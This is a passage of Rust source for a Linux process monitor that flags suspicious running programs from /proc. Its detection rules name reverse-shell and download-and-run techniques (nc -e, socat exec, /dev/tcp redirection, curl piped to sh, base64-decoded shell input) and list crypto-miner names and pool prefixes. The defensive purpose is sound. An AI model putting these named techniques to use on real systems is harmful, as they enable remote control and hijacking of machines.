//! The programs running on this computer, and which of them look
//! suspicious.
//!
//! Foil does not guess. Each sign below is something a desktop program
//! does not do, or rarely does, that malware on Linux does all the time:
//! running from a file that was deleted, or from memory only; running from
//! a folder anyone can write to and that is emptied at restart; dressing up
//! as a kernel thread or a system program; mining crypto currency; a shell
//! whose input comes from another computer; libraries forced into it from
//! odd places; a program in the system folders that no package put there.
//! A strong sign alone makes a program suspicious; a notable one only
//! counts together with another. An agent may explain what Foil found, but
//! never decides it (see `ai`).
//!
//! Everything is read from `/proc` as the user, without privileges: of
//! other users' programs (system services) Foil sees the name and the
//! command line, not the program file, so only the signs in those count.
//! Cheap enough to read every few seconds; `latest` keeps one reading for
//! everyone in this process (the window, the bar's status, the background
//! watch).

use crate::net::{Proto, Socket};
use crate::quarantine::Held;
use serde::Serialize;
use std::collections::{BTreeSet, HashMap, HashSet};
use std::hash::{BuildHasher, RandomState};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime};

/// How much a sign weighs.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
pub enum Weight {
    /// Counts only together with another sign.
    Notable,
    /// Enough by itself.
    Strong,
}

/// One thing about a running program that desktop programs do not do.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize)]
#[serde(tag = "kind", rename_all = "camelCase")]
pub enum Sign {
    /// Foil moved its program file to quarantine (and perhaps deleted it
    /// there) while it ran, and it still runs.
    Quarantined { held: Held },
    /// Runs from a program file that was deleted and not replaced.
    Deleted { path: String, strong: bool },
    /// Runs from memory only: there is no program file at all.
    Memory { name: String },
    /// Its program file is in a folder anyone can write to and that is
    /// emptied: /tmp, /dev/shm.
    Temporary { path: String, strong: bool },
    /// Its command line poses as a kernel thread: "[kworker/0:1]".
    KernelName { shown: String },
    /// Named like a system program, but runs another file.
    Masquerade { name: String, path: String },
    /// Mines crypto currency (by its name or its arguments).
    Miner { what: String },
    /// A shell or interpreter whose input or output is a connection to
    /// another computer.
    RemoteShell { remote: String },
    /// Its command line opens a raw connection or fetches code and runs it.
    Fetches { what: String, strong: bool },
    /// A library forced into it with LD_PRELOAD, from an unusual place.
    Preload { lib: String, strong: bool },
    /// Another program is attached to it, as a debugger would be.
    Traced { by: String },
    /// A program file in the system folders that no installed package put
    /// there.
    Unpackaged { path: String },
    /// Has kept most of a processor core busy for a long time.
    Busy { percent: u32, minutes: u64 },
}

impl Sign {
    pub fn weight(&self) -> Weight {
        let strong = match self {
            // Flagged by the scanner and still running; moved by the
            // user's own choice, it says nothing about malware.
            Sign::Quarantined { held } => held.flagged.is_some(),
            Sign::Deleted { strong, .. }
            | Sign::Temporary { strong, .. }
            | Sign::Fetches { strong, .. }
            | Sign::Preload { strong, .. } => *strong,
            Sign::Memory { .. }
            | Sign::KernelName { .. }
            | Sign::Masquerade { .. }
            | Sign::Miner { .. }
            | Sign::RemoteShell { .. } => true,
            Sign::Traced { .. } | Sign::Unpackaged { .. } | Sign::Busy { .. } => false,
        };
        if strong {
            Weight::Strong
        } else {
            Weight::Notable
        }
    }

    /// A short name for it: "Runs from memory".
    pub fn title(&self) -> String {
        match self {
            Sign::Quarantined { .. } => "Still runs, though Foil took its file away".into(),
            Sign::Deleted { .. } => "Its program file was deleted".into(),
            Sign::Memory { .. } => "Runs from memory only".into(),
            Sign::Temporary { .. } => "Runs from a temporary folder".into(),
            Sign::KernelName { .. } => "Poses as part of the system".into(),
            Sign::Masquerade { name, .. } => format!("Named {name}, but is another program"),
            Sign::Miner { .. } => "Mines crypto currency".into(),
            Sign::RemoteShell { .. } => "A shell controlled from another computer".into(),
            Sign::Fetches { .. } => "Fetches code or opens a raw connection".into(),
            Sign::Preload { .. } => "Has a library forced into it".into(),
            Sign::Traced { by } => format!("{by} is attached to it"),
            Sign::Unpackaged { .. } => "Not from any installed package".into(),
            Sign::Busy { percent, .. } => format!("Busy at {percent}% for a long time"),
        }
    }

    /// One or two plain sentences: what Foil saw and why it matters.
    pub fn why(&self) -> String {
        match self {
            Sign::Quarantined { held } => {
                let file = held
                    .original
                    .as_ref()
                    .map_or(String::new(), |p| format!(" ({p})"));
                let did = match (held.by_hand, held.deleted) {
                    (true, false) => {
                        format!("You moved its program file{file} to quarantine while it ran.")
                    }
                    (true, true) => format!(
                        "You moved its program file{file} to quarantine while it ran, and the file was deleted there."
                    ),
                    (false, false) => format!("Its program file{file} is in Foil's quarantine."),
                    (false, true) => format!(
                        "Its program file{file} was in Foil's quarantine and was deleted there."
                    ),
                };
                let means = match &held.flagged {
                    Some(sig) => format!(
                        "The scanner flagged that file as {sig}, and the program started from it is still active: stop it."
                    ),
                    None if held.by_hand => {
                        "No scan flagged it, so this is no sign of malware.".into()
                    }
                    None => "Foil no longer knows why it was moved there.".into(),
                };
                format!(
                    "{did} That does not stop a program that already runs: it goes on until you stop it. {means}"
                )
            }
            Sign::Deleted { path, .. } => format!(
                "It still runs, but its program file ({path}) was deleted and nothing took its place. Malware often deletes itself after it starts, so nothing is left to find on disk. A program that was uninstalled while it ran looks the same."
            ),
            Sign::Memory { name } => format!(
                "It has no program file at all: it was loaded straight into memory (as “{name}”). That leaves nothing on disk for a virus scanner to check, which is why malware does it."
            ),
            Sign::Temporary { path, .. } => format!(
                "It runs from {path}. Anyone on this computer can put files there and they disappear at restart, so it is where downloaded malware is dropped and run. Programs you install never run from there."
            ),
            Sign::KernelName { shown } => format!(
                "Its command line reads “{shown}”, the way the kernel's own threads are listed. Those have no command line at all: an ordinary program wrote this to hide among them."
            ),
            Sign::Masquerade { name, path } => format!(
                "It calls itself {name}, the name of a system program, but runs {path}. Malware takes such names so a list of programs looks normal."
            ),
            Sign::Miner { what } => format!(
                "It shows the signs of a crypto currency miner ({what}). Miners are the most common malware on Linux: they use your processor and power to make money for someone else."
            ),
            Sign::RemoteShell { remote } => format!(
                "A shell or script interpreter whose input or output is a network connection to {remote}. That is how a “reverse shell” works: whoever is at that address types the commands."
            ),
            Sign::Fetches { what, .. } => format!(
                "Its command line {what}. Installers sometimes do this; an attack that got in does it to fetch the rest of itself."
            ),
            Sign::Preload { lib, .. } => format!(
                "Every program it starts is made to load {lib} first (LD_PRELOAD). Some tools do this on purpose (game overlays); malware does it to hide files and programs or to read what you type."
            ),
            Sign::Traced { by } => format!(
                "{by} is attached to it the way a debugger is, and can read and change everything in it. Unless you are debugging it, nothing should be."
            ),
            Sign::Unpackaged { path } => format!(
                "{path} is in the system folders, but no installed package put it there. Putting a file there takes the administrator's password; a program installed by hand looks the same."
            ),
            Sign::Busy { percent, minutes } => format!(
                "It has used {percent}% of a processor core on average for the {minutes} minutes it has been running. Hidden miners do that; so do games, builds and video work."
            ),
        }
    }

    /// The part of it that comes from the machine: a path, an address.
    pub fn detail(&self) -> String {
        match self {
            Sign::Quarantined { held } => held.original.clone().unwrap_or_else(|| held.id.clone()),
            Sign::Deleted { path, .. }
            | Sign::Temporary { path, .. }
            | Sign::Unpackaged { path } => path.clone(),
            Sign::Masquerade { path, .. } => path.clone(),
            Sign::Memory { name } => name.clone(),
            Sign::KernelName { shown } => shown.clone(),
            Sign::Miner { what } | Sign::Fetches { what, .. } => what.clone(),
            Sign::RemoteShell { remote } => remote.clone(),
            Sign::Preload { lib, .. } => lib.clone(),
            Sign::Traced { by } => by.clone(),
            Sign::Busy { percent, minutes } => format!("{percent}% for {minutes} min"),
        }
    }
}

/// How a program stands, from its signs.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
pub enum Standing {
    /// One notable sign: shown, never counted.
    Unusual,
    /// Two notable signs or more: worth a look.
    Doubtful,
    /// A strong sign: action needed.
    Suspicious,
}

/// The standing of a program with these signs; `None` without any.
pub fn standing(signs: &[Sign]) -> Option<Standing> {
    if signs.iter().any(|s| s.weight() == Weight::Strong) {
        Some(Standing::Suspicious)
    } else if signs.len() >= 2 {
        Some(Standing::Doubtful)
    } else if signs.len() == 1 {
        Some(Standing::Unusual)
    } else {
        None
    }
}

/// A program started by another one, directly or further down.
#[derive(Debug, Clone, PartialEq, Default, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Child {
    pub name: String,
    pub pid: u32,
    /// Remote addresses it is connected to over TCP.
    pub remotes: Vec<String>,
    /// Ports it listens on: "tcp 127.0.0.1:3773".
    pub ports: Vec<String>,
    /// UDP sockets it holds. Where those go cannot be read from `/proc`.
    pub udp: usize,
}

/// Most of the programs below one that are listed.
const MAX_CHILDREN: usize = 20;

/// A running program (one process), with the signs Foil found in it.
#[derive(Debug, Clone, PartialEq, Default, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Program {
    /// "4242@81234": its id and start time, so a new process that reuses
    /// the id is never taken for this one.
    pub key: String,
    pub pid: u32,
    /// Clock ticks after boot, as `/proc/<pid>/stat` gives it.
    pub start_ticks: u64,
    /// Its name, as the kernel keeps it (at most 15 characters).
    pub name: String,
    /// The program file, as the kernel names it ("/tmp/x (deleted)"),
    /// when Foil may read it (the user's own programs).
    pub exe: Option<String>,
    pub args: Vec<String>,
    pub uid: u32,
    pub user: String,
    /// When it started, in seconds since 1970.
    pub started: u64,
    /// Its parents, nearest first: "bash (4100)".
    pub parents: Vec<String>,
    /// Remote addresses it is connected to: "203.0.113.9:4444".
    pub remotes: Vec<String>,
    /// Ports it listens on: "tcp 127.0.0.1:3773".
    pub ports: Vec<String>,
    /// UDP sockets it holds. Where those go cannot be read from `/proc`.
    pub udp: usize,
    /// The programs it started, and those they started.
    pub children: Vec<Child>,
    /// The systemd service it runs in.
    pub service: Option<crate::unit::Service>,
    /// Its program file is in Foil's quarantine, or was deleted there.
    pub held: Option<Held>,
    /// Memory in use (resident), in KiB.
    pub memory_kb: u64,
    /// Processor use since it started, in percent of one core.
    pub cpu: f32,
    pub signs: Vec<Sign>,
    /// The user said this program is expected (`identity`).
    pub expected: bool,
    /// `None` without any sign.
    pub standing: Option<Standing>,
    /// Held still (by Foil's Pause, or by a `kill -STOP`): it keeps its
    /// memory and its connections, and uses no processor until resumed.
    pub paused: bool,
}

impl Program {
    /// It counts against the verdict.
    pub fn counts(&self) -> bool {
        !self.expected && self.standing >= Some(Standing::Doubtful)
    }

    /// What "This is expected" remembers: the program file, or the name for
    /// a program whose file Foil cannot see.
    pub fn identity(&self) -> String {
        held_identity(self.held.as_ref(), self.exe.as_deref(), &self.name)
    }

    /// The command line as one line, for the window (never sent as it is:
    /// see `redacted_args`).
    pub fn command_line(&self) -> String {
        self.args.join(" ")
    }

    /// The program file without the kernel's " (deleted)".
    pub fn path(&self) -> Option<&str> {
        self.exe
            .as_deref()
            .map(|e| e.strip_suffix(DELETED).unwrap_or(e))
    }

    /// Its program file is still there to scan or show.
    pub fn file_present(&self) -> bool {
        self.held.is_none()
            && self
                .path()
                .is_some_and(|p| p.starts_with('/') && Path::new(p).is_file())
            && !self
                .signs
                .iter()
                .any(|s| matches!(s, Sign::Deleted { .. } | Sign::Memory { .. }))
    }
}

/// A program whose file Foil moved is still the one at its old place.
fn held_identity(held: Option<&Held>, exe: Option<&str>, name: &str) -> String {
    match held.and_then(|h| h.original.as_deref()) {
        Some(p) => identity(Some(p), name),
        None => identity(exe, name),
    }
}

fn identity(exe: Option<&str>, name: &str) -> String {
    match exe {
        Some(e) if !e.starts_with("/memfd:") => {
            format!("exe:{}", e.strip_suffix(DELETED).unwrap_or(e))
        }
        _ => format!("name:{name}"),
    }
}

/// One look at every running program.
#[derive(Debug, Clone, PartialEq, Default, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Report {
    /// When, in seconds since 1970; 0: never looked.
    pub time: u64,
    /// Programs running, kernel threads not counted.
    pub running: usize,
    /// Of those, the ones whose program file Foil may not see (other
    /// users'): only their name and command line were checked.
    pub partly: usize,
    /// Every running program, the most suspicious first, then the busiest.
    pub programs: Vec<Program>,
    /// Libraries `/etc/ld.so.preload` forces into every program on the
    /// computer: a rootkit's favourite place.
    pub preload_all: Vec<String>,
    /// The package list could be read, so programs in the system folders
    /// were checked against it.
    pub packages: bool,
}

impl Report {
    /// The programs that count against the verdict.
    pub fn counted(&self) -> impl Iterator<Item = &Program> {
        self.programs.iter().filter(|s| s.counts())
    }

    /// The programs with at least one sign.
    pub fn with_signs(&self) -> impl Iterator<Item = &Program> {
        self.programs.iter().filter(|s| s.standing.is_some())
    }

    pub fn find(&self, key: &str) -> Option<&Program> {
        self.programs.iter().find(|s| s.key == key)
    }
}

// ---------------------------------------------------------------- reading

const DELETED: &str = " (deleted)";
/// USER_HZ: what `/proc` counts times in, on every Linux architecture Foil
/// runs on.
const TICKS: u64 = 100;

/// What Foil read about one process. Plain data, so the checks can be
/// tested without a running program.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Raw {
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    pub name: String,
    pub args: Vec<String>,
    /// `/proc/<pid>/exe` as the kernel reads it, " (deleted)" included;
    /// `None` when Foil may not read it.
    pub exe: Option<String>,
    /// A file is at the program's path now (one replaced while it runs, by
    /// an update).
    pub exe_replaced: bool,
    /// What Foil itself did with that file.
    pub held: Option<Held>,
    /// It sees another set of folders than Foil (a container, a Flatpak):
    /// its paths do not mean what they mean here.
    pub elsewhere: bool,
    pub tracer: Option<String>,
    /// Its LD_PRELOAD, when Foil may read its environment.
    pub preload: Vec<String>,
    /// Socket inodes behind its input, output and error.
    pub std_sockets: Vec<u64>,
    /// Every socket inode it holds; read for shells, interpreters and
    /// download tools only.
    pub sockets: Vec<u64>,
    /// Processor time used, in clock ticks.
    pub cpu_ticks: u64,
    /// Resident memory, in KiB.
    pub memory_kb: u64,
    /// Started, in clock ticks after boot.
    pub start_ticks: u64,
    /// Stopped by a signal (state T in `/proc/<pid>/stat`).
    pub stopped: bool,
}

/// What the checks need beyond one process.
pub struct Ctx<'a> {
    /// Seconds since boot, now.
    pub uptime: u64,
    /// Whether a system path is in a package; `None` without a package list.
    pub packaged: Option<&'a dyn Fn(&str) -> bool>,
    /// Connected TCP sockets to other computers, by inode: "203.0.113.9:4444".
    pub remote: &'a HashMap<u64, String>,
    pub home: &'a Path,
}

/// Every sign of one process.
pub fn signs(r: &Raw, cx: &Ctx) -> Vec<Sign> {
    let mut out = Vec::new();
    let joined = r.args.join(" ");
    let lower = joined.to_lowercase();
    let base = basename(&r.name).to_lowercase();
    let argv0 = r
        .args
        .first()
        .map(|a| basename(a.split(' ').next().unwrap_or(a)).to_lowercase())
        .unwrap_or_default();

    // A command line that reads like a kernel thread's. Real ones have
    // none, and are children of kthreadd (2).
    let bracketed = |s: &str| {
        let s = s.trim();
        s.len() > 2 && s.starts_with('[') && s.ends_with(']')
    };
    if r.ppid != 2
        && r.pid != 2
        && (bracketed(&joined) || r.args.first().is_some_and(|a| bracketed(a)))
    {
        out.push(Sign::KernelName {
            shown: joined.trim().to_string(),
        });
    }

    if let Some(what) = miner(&base, &argv0, &lower) {
        out.push(Sign::Miner { what });
    }

    let fetcher = matches!(
        base.as_str(),
        "nc" | "ncat" | "netcat" | "socat" | "curl" | "wget"
    );
    // Words in a command line are only words (a script may be passed
    // around as text, to run elsewhere): strong only while the program is
    // connected to another computer.
    let connected = r.sockets.iter().any(|i| cx.remote.contains_key(i));
    if (interpreter(&base) || fetcher)
        && let Some((what, strong)) = fetches(&base, &r.args, &lower)
    {
        out.push(Sign::Fetches {
            what,
            strong: strong && connected,
        });
    }

    if interpreter(&base)
        && let Some(remote) = r.std_sockets.iter().find_map(|i| cx.remote.get(i))
    {
        out.push(Sign::RemoteShell {
            remote: remote.clone(),
        });
    }

    if let Some(by) = &r.tracer
        && !DEBUGGERS.contains(&basename(by))
    {
        out.push(Sign::Traced { by: by.clone() });
    }

    if let Some(exe) = &r.exe {
        if let Some(name) = exe.strip_prefix("/memfd:") {
            // runc, Docker's runner, copies itself into memory on purpose.
            if !name.starts_with("runc") {
                out.push(Sign::Memory {
                    name: name.strip_suffix(DELETED).unwrap_or(name).to_string(),
                });
            }
        } else if !r.elsewhere {
            path_signs(r, exe, &[&base, &argv0], cx, &mut out);
        }
    }

    for lib in &r.preload {
        if let Some(strong) = odd_library(lib, cx.home) {
            out.push(Sign::Preload {
                lib: lib.clone(),
                strong,
            });
            break;
        }
    }
    out
}

/// The signs in where its program file is.
fn path_signs(r: &Raw, exe: &str, names: &[&str], cx: &Ctx, out: &mut Vec<Sign>) {
    let deleted = exe.ends_with(DELETED);
    let path = exe.strip_suffix(DELETED).unwrap_or(exe);
    let temp = temporary(path);
    let hidden = basename(path).starts_with('.');
    if let Some(held) = &r.held {
        out.push(Sign::Quarantined { held: held.clone() });
    } else if deleted && !r.exe_replaced {
        out.push(Sign::Deleted {
            path: path.to_string(),
            strong: temp.is_some() || hidden,
        });
    }
    if let Some(strong) = temp {
        out.push(Sign::Temporary {
            path: path.to_string(),
            strong: strong || hidden,
        });
    }
    // A system program's name on another file. The kernel keeps 15
    // characters of a name.
    // A system program's name, as the kernel keeps it (15 characters) or
    // in the command line, on another file.
    let file = basename(path).to_lowercase();
    let posed = names.iter().find(|base| {
        let short: String = base.chars().take(15).collect();
        (SYSTEM_NAMES.contains(base) || base.starts_with("kworker/")) && !file.starts_with(&short)
    });
    if let Some(name) = posed
        && !(path.starts_with("/usr/") && cx.packaged.is_some_and(|p| p(path)))
    {
        out.push(Sign::Masquerade {
            name: name.to_string(),
            path: path.to_string(),
        });
    }
    if !deleted
        && path.starts_with("/usr/")
        && !path.starts_with("/usr/local/")
        && cx.packaged.is_some_and(|p| !p(path))
    {
        out.push(Sign::Unpackaged {
            path: path.to_string(),
        });
    }
    // Most of a core for 15 minutes or more, from a program no package
    // installed (games, builds and video work from packages are left out).
    let secs = cx.uptime.saturating_sub(r.start_ticks / TICKS);
    let installed = path.starts_with("/usr/") && cx.packaged.is_none_or(|p| p(path));
    if secs >= 15 * 60 && !installed {
        let percent = (r.cpu_ticks / TICKS * 100 / secs.max(1)) as u32;
        if percent >= 80 {
            out.push(Sign::Busy {
                percent,
                minutes: secs / 60,
            });
        }
    }
}

/// Debuggers and tracers a person attaches on purpose.
const DEBUGGERS: &[&str] = &[
    "gdb",
    "gdbserver",
    "lldb",
    "lldb-server",
    "strace",
    "ltrace",
    "rr",
    "valgrind",
    "perf",
    "codelldb",
    "bpftrace",
    "uftrace",
];

/// Names of system programs that malware likes to take.
const SYSTEM_NAMES: &[&str] = &[
    "sshd",
    "syslogd",
    "systemd",
    "init",
    "kthreadd",
    "cron",
    "crond",
    "dbus-daemon",
    "rsyslogd",
    "udevd",
    "systemd-udevd",
    "systemd-journal",
    "polkitd",
    "networkmanager",
    "agetty",
    "login",
];

/// Shells and script interpreters: what an attacker drives.
fn interpreter(base: &str) -> bool {
    matches!(
        base,
        "sh" | "bash"
            | "dash"
            | "zsh"
            | "fish"
            | "ksh"
            | "mksh"
            | "tcsh"
            | "csh"
            | "ash"
            | "busybox"
            | "perl"
            | "ruby"
            | "php"
            | "lua"
    ) || base.starts_with("python")
}

/// What gives a miner away: its name, or the mining pool in its arguments.
fn miner(base: &str, argv0: &str, lower: &str) -> Option<String> {
    const NAMES: &[&str] = &[
        "xmrig",
        "xmr-stak",
        "minerd",
        "cpuminer",
        "cgminer",
        "bfgminer",
        "ethminer",
        "nbminer",
        "lolminer",
        "phoenixminer",
        "t-rex",
        "nanominer",
        "srbminer",
        "gminer",
        "teamredminer",
        "kdevtmpfsi",
        "kinsing",
    ];
    if let Some(n) = NAMES
        .iter()
        .find(|n| base.starts_with(*n) || argv0.starts_with(*n))
    {
        return Some(format!("the name {n}"));
    }
    const ARGS: &[&str] = &[
        "stratum+tcp://",
        "stratum+ssl://",
        "stratum2+tcp://",
        "stratum+tls://",
        "--donate-level",
        "--randomx",
        "cryptonight",
    ];
    ARGS.iter()
        .find(|a| lower.contains(*a))
        .map(|a| format!("“{}” in its arguments", a.trim_end_matches("://")))
}

/// A command line that opens a raw connection or runs what it downloads.
fn fetches(base: &str, args: &[String], lower: &str) -> Option<(String, bool)> {
    let has = |w: &str| lower.contains(w);
    let piped_to_shell = |l: &str| {
        l.split('|').skip(1).any(|part| {
            matches!(
                part.split_whitespace().next().map(basename),
                Some("sh" | "bash" | "zsh" | "dash")
            )
        })
    };
    if raw_connection(lower) {
        return Some((
            "opens a raw network connection through /dev/tcp".into(),
            true,
        ));
    }
    if matches!(base, "nc" | "ncat" | "netcat")
        && args.iter().skip(1).any(|a| {
            a == "-e" || a == "-c" || a.starts_with("--exec") || a.starts_with("--sh-exec")
        })
    {
        return Some(("hands a shell to a network connection (nc -e)".into(), true));
    }
    if base == "socat" && (has("exec:") || has("system:")) {
        return Some((
            "hands a program to a network connection (socat exec)".into(),
            true,
        ));
    }
    if has("mkfifo") && (has(" nc ") || has("ncat") || has("netcat")) {
        return Some((
            "ties a shell to a network connection through a pipe".into(),
            true,
        ));
    }
    if (has("base64 -d") || has("base64 --decode")) && piped_to_shell(lower) {
        return Some(("decodes hidden code and runs it".into(), true));
    }
    if (base.starts_with("python") || base == "perl" || base == "ruby" || base == "php")
        && has("socket")
        && (has("subprocess") || has("pty") || has("exec") || has("/bin/sh") || has("dup2"))
    {
        return Some((
            "wires a network connection to a shell in a one-line script".into(),
            true,
        ));
    }
    if (has("curl ") || has("wget ")) && piped_to_shell(lower) {
        return Some(("downloads a script and runs it at once".into(), false));
    }
    None
}

/// A redirection to `/dev/tcp/HOST/PORT` (or udp): how a shell opens a
/// connection by itself. Only mentioning the path is not it.
fn raw_connection(lower: &str) -> bool {
    ["/dev/tcp/", "/dev/udp/"].iter().any(|dev| {
        lower.match_indices(dev).any(|(i, _)| {
            let before = lower[..i].trim_end();
            let redirected =
                before.ends_with('>') || before.ends_with('<') || before.ends_with(">&");
            let mut target = lower[i + dev.len()..].splitn(2, '/');
            let host = target.next().unwrap_or("");
            let port: String = target
                .next()
                .unwrap_or("")
                .chars()
                .take_while(|c| c.is_ascii_digit())
                .collect();
            redirected
                && !host.is_empty()
                && !host.contains(char::is_whitespace)
                && !port.is_empty()
        })
    })
}

/// A temporary folder the path is in: `Some(true)` for memory-backed ones
/// (/dev/shm), where nothing but malware runs programs. AppImages and
/// `go run` run from /tmp on purpose; those are left out.
fn temporary(path: &str) -> Option<bool> {
    if path.starts_with("/dev/shm/") || path.starts_with("/run/shm/") {
        return Some(true);
    }
    let rest = path
        .strip_prefix("/tmp/")
        .or_else(|| path.strip_prefix("/var/tmp/"))?;
    const ON_PURPOSE: &[&str] = &[".mount_", "go-build", "cargo-install", "rustc", "bazel"];
    if ON_PURPOSE.iter().any(|p| rest.starts_with(p)) {
        return None;
    }
    // A hidden folder right in /tmp ("/tmp/.x/miner") is how droppers hide.
    Some(rest.starts_with('.') && rest.contains('/'))
}

/// An LD_PRELOAD library from an unusual place: `Some(true)` from a
/// temporary folder, a hidden file or a file that is not there.
fn odd_library(lib: &str, home: &Path) -> Option<bool> {
    let lib = lib.trim();
    if lib.is_empty() {
        return None;
    }
    // A bare name is looked up in the system's library folders.
    if !lib.contains('/') {
        return None;
    }
    if temporary(lib).is_some() || basename(lib).starts_with('.') {
        return Some(true);
    }
    let usual = [
        PathBuf::from("/usr/lib"),
        PathBuf::from("/usr/lib32"),
        PathBuf::from("/usr/lib64"),
        PathBuf::from("/opt"),
        home.join(".local/share/Steam"),
        home.join(".steam"),
        PathBuf::from("/app"),
    ];
    if usual.iter().any(|u| Path::new(lib).starts_with(u)) {
        return None;
    }
    // Steam and Proton put "$LIB" and "$PLATFORM" in the path for the
    // loader to fill in.
    if lib.contains('$') {
        return None;
    }
    Some(!Path::new(lib).exists())
}

fn basename(p: &str) -> &str {
    p.rsplit('/').next().unwrap_or(p)
}

/// Read one process; `None` when it is gone, or a kernel thread.
pub fn read(proc: &Path, pid: u32, own_ns: Option<&str>) -> Option<Raw> {
    let dir = proc.join(pid.to_string());
    let stat = std::fs::read_to_string(dir.join("stat")).ok()?;
    let open = stat.find('(')?;
    let close = stat.rfind(')')?;
    let name = stat.get(open + 1..close)?.to_string();
    let f: Vec<&str> = stat.get(close + 1..)?.split_whitespace().collect();
    // Fields 3 on: state, ppid, … utime (14), stime (15) … starttime (22).
    let ppid: u32 = f.get(1)?.parse().ok()?;
    let flags: u64 = f.get(6)?.parse().ok()?;
    const PF_KTHREAD: u64 = 0x0020_0000;
    if flags & PF_KTHREAD != 0 || pid == 2 {
        return None;
    }
    let utime: u64 = f.get(11)?.parse().ok()?;
    let stime: u64 = f.get(12)?.parse().ok()?;
    let start_ticks: u64 = f.get(19)?.parse().ok()?;
    let status = std::fs::read_to_string(dir.join("status")).unwrap_or_default();
    let field = |k: &str| {
        status
            .lines()
            .find_map(|l| l.strip_prefix(k))
            .and_then(|v| v.split_whitespace().next())
            .and_then(|v| v.parse::<u32>().ok())
    };
    let uid = field("Uid:")?;
    let memory_kb = field("VmRSS:").map_or(0, u64::from);
    let tracer = field("TracerPid:")
        .filter(|t| *t != 0)
        .map(|t| comm(proc, t).unwrap_or_else(|| t.to_string()));
    let args: Vec<String> = std::fs::read(dir.join("cmdline"))
        .map(|b| {
            b.split(|c| *c == 0)
                .filter(|a| !a.is_empty())
                .map(|a| String::from_utf8_lossy(a).into_owned())
                .collect()
        })
        .unwrap_or_default();
    let exe = std::fs::read_link(dir.join("exe"))
        .ok()
        .map(|p| p.to_string_lossy().into_owned());
    let exe_replaced = exe
        .as_deref()
        .and_then(|e| e.strip_suffix(DELETED))
        .is_some_and(|p| Path::new(p).is_file());
    let elsewhere = match (own_ns, std::fs::read_link(dir.join("ns/mnt"))) {
        (Some(mine), Ok(theirs)) => theirs.to_string_lossy() != mine,
        _ => false,
    };
    let preload = std::fs::read(dir.join("environ"))
        .ok()
        .and_then(|env| {
            env.split(|c| *c == 0)
                .find_map(|kv| kv.strip_prefix(b"LD_PRELOAD="))
                .map(|v| {
                    String::from_utf8_lossy(v)
                        .split([' ', ':'])
                        .filter(|s| !s.is_empty())
                        .map(str::to_string)
                        .collect()
                })
        })
        .unwrap_or_default();
    let lower = basename(&name).to_lowercase();
    let (std_sockets, sockets) = if interpreter(&lower)
        || matches!(
            lower.as_str(),
            "nc" | "ncat" | "netcat" | "socat" | "curl" | "wget"
        ) {
        let fds: Vec<(u32, u64)> = std::fs::read_dir(dir.join("fd"))
            .into_iter()
            .flatten()
            .flatten()
            .filter_map(|e| {
                let fd = e.file_name().to_string_lossy().parse().ok()?;
                Some((fd, crate::sockets::inode_of(&e.path())?))
            })
            .collect();
        (
            fds.iter()
                .filter(|(fd, _)| *fd < 3)
                .map(|(_, i)| *i)
                .collect(),
            fds.iter().map(|(_, i)| *i).collect(),
        )
    } else {
        (Vec::new(), Vec::new())
    };
    Some(Raw {
        pid,
        ppid,
        uid,
        name,
        args,
        exe,
        exe_replaced,
        held: None,
        elsewhere,
        tracer,
        preload,
        std_sockets,
        sockets,
        cpu_ticks: utime + stime,
        memory_kb,
        start_ticks,
        stopped: f.first() == Some(&"T"),
    })
}

fn comm(proc: &Path, pid: u32) -> Option<String> {
    std::fs::read_to_string(proc.join(pid.to_string()).join("comm"))
        .ok()
        .map(|s| s.trim().to_string())
}

/// Connected TCP sockets to another computer, by inode.
fn remotes(sockets: &[Socket]) -> HashMap<u64, String> {
    sockets
        .iter()
        .filter(|s| s.is_established())
        .filter_map(|s| {
            let ip = match s.remote {
                std::net::IpAddr::V6(v6) => v6
                    .to_ipv4_mapped()
                    .map(std::net::IpAddr::V4)
                    .unwrap_or(s.remote),
                v4 => v4,
            };
            (!ip.is_loopback() && !ip.is_unspecified())
                .then(|| (s.inode, crate::net::fmt_addr(&ip, s.remote_port)))
        })
        .collect()
}

/// What a process has open to the network, by socket inode.
enum Open {
    /// Listens: "tcp 127.0.0.1:3773".
    Port(String),
    Udp,
}

fn open_sockets(sockets: &[Socket]) -> HashMap<u64, Open> {
    let mut out = HashMap::new();
    for s in sockets {
        if s.is_listening() {
            let at = crate::net::fmt_addr(&s.local, s.local_port);
            let port = format!("{} {at}", s.proto.label().to_lowercase());
            out.insert(s.inode, Open::Port(port));
        } else if s.proto == Proto::Udp {
            out.insert(s.inode, Open::Udp);
        }
    }
    out
}

/// The processes below `pid`, nearest first.
pub fn below(pid: u32, parents: &HashMap<u32, u32>) -> Vec<u32> {
    below_in(pid, &started_by(parents))
}

/// The processes each one started, from the parent of each.
fn started_by(parents: &HashMap<u32, u32>) -> HashMap<u32, Vec<u32>> {
    let mut out: HashMap<u32, Vec<u32>> = HashMap::new();
    for (pid, up) in parents {
        out.entry(*up).or_default().push(*pid);
    }
    out
}

fn below_in(pid: u32, started: &HashMap<u32, Vec<u32>>) -> Vec<u32> {
    let mut out: Vec<u32> = Vec::new();
    let mut seen = HashSet::from([pid]);
    let mut from = vec![pid];
    while !from.is_empty() {
        let mut next: Vec<u32> = from
            .iter()
            .filter_map(|p| started.get(p))
            .flatten()
            .copied()
            .filter(|p| seen.insert(*p))
            .collect();
        next.sort_unstable();
        out.extend(&next);
        from = next;
    }
    out
}

/// The files installed packages put in the system folders, from pacman's
/// own list. `None` on a system without pacman.
///
/// A desktop has some 300,000 of them, which as text take tens of megabytes
/// for as long as Foil runs. Foil only ever asks whether one path is there,
/// so it keeps a 64-bit hash of each, sorted. The hash is keyed with numbers
/// drawn when the list is read: nobody can make up a path that passes for
/// one in a package.
pub struct Packages {
    key: RandomState,
    files: Vec<u64>,
}

impl Packages {
    pub fn load(db: &Path) -> Option<Packages> {
        use std::io::Read;
        let key = RandomState::new();
        let mut files = Vec::new();
        // One buffer for every list, and one for a path.
        let mut text = Vec::new();
        for entry in std::fs::read_dir(db).ok()?.flatten() {
            text.clear();
            if std::fs::File::open(entry.path().join("files"))
